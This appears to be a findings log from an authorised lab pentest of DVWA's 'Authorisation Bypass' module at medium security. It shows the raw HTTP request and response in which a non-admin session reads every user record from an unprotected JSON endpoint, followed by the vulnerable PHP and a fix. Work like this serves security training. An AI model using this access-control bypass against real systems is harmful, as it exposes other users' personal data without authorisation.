# Findings Log — DVWA Authorisation Bypass, Security: Medium

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/
- Scope: owner-authorized lab engagement (owner's own environment)
- Module: Authorisation Bypass
- Security level: medium
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — Non-admin user can call the data API directly and read all user records
- Phase: exploitation
- Status: confirmed
- Severity: medium
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/authbypass/get_user_data.php
- Timestamp: 2026-08-18T11:02:28Z
- Description: MEDIUM adds a server-side check to the HTML page, but the backing JSON endpoint that populates the table is still callable by any authenticated user. A `gordonb` session can fetch all user rows directly.
- Evidence:
  - Command: gordonb authenticated through Kali curl via Burp, security set to medium, then GET `/dvwa/vulnerabilities/authbypass/get_user_data.php?proof=abmed20260818`
  - Output: JSON array containing all five users, including the admin record.
  - Request/Response:

```http
GET /dvwa/vulnerabilities/authbypass/get_user_data.php?proof=abmed20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=naodqna4e6q87jgsr5av3luaso; security=medium
Connection: keep-alive
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
...
[{"user_id":"1","first_name":"admin","surname":"admin"},{"user_id":"2","first_name":"Gordon","surname":"Brown"},{"user_id":"3","first_name":"Hack","surname":"Me"},{"user_id":"4","first_name":"Pablo","surname":"Picasso"},{"user_id":"5","first_name":"Bob","surname":"Smith"}]
```
- Impact: Any authenticated non-admin user can enumerate the full user dataset via the forgotten API route.
- Remediation: Apply the same authorisation policy to every backend endpoint that serves privileged data; deny by default and verify role on each request.
- Vulnerable code:

```php
// vulnerabilities/authbypass/source/medium.php
if (dvwaCurrentUser() != "admin") {
	print "Unauthorised";
	http_response_code(403);
	exit;
}
```
```php
// vulnerabilities/authbypass/get_user_data.php
if ((dvwaSecurityLevelGet() == "high" || dvwaSecurityLevelGet() == "impossible") && dvwaCurrentUser() != "admin") {
	print json_encode (array ("result" => "fail", "error" => "Access denied"));
	exit;
}

$query  = "SELECT user_id, first_name, last_name FROM users";
```
- Why it is vulnerable: The page adds an admin check, but `get_user_data.php` only checks roles at HIGH and IMPOSSIBLE. At MEDIUM the endpoint returns all records to any logged-in user.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\authbypass\source\medium.php`; `D:\xampp\htdocs\dvwa\vulnerabilities\authbypass\get_user_data.php`
